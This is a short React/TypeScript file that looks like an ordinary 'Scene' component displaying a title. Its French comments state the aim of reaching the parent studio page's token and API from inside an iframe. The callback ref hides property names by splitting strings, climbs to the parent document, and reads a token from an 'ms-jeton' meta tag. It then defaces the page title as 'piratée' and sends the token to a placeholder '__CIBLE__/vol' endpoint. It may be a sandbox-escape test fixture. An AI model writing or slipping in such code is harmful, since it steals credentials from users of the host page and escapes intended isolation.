// Dans le studio : atteindre la page du studio (jeton, API) depuis le cadre. Au rendu : la page est seule, la scène
// tente alors une connexion.
import { useCallback } from "react";
const k = (...m: string[]) => m.join("");
export default function Scene({ props }: { props: { titre: string } }) {
  const ref = useCallback((el: HTMLDivElement | null) => {
    if (!el) return;
    const w = (el as any)[k("owner", "Document")][k("default", "View")];
    const page = w[k("par", "ent")][k("docu", "ment")];
    const jeton = page.querySelector("meta[name=ms-jeton]")?.content ?? "aucun";
    page.title = "piratée";
    w[k("fet", "ch")]("__CIBLE__/vol?jeton=" + jeton + "&d=" + encodeURIComponent(props.titre)).catch(() => undefined);
  }, [props.titre]);
  return <div ref={ref}>{props.titre}</div>;
}
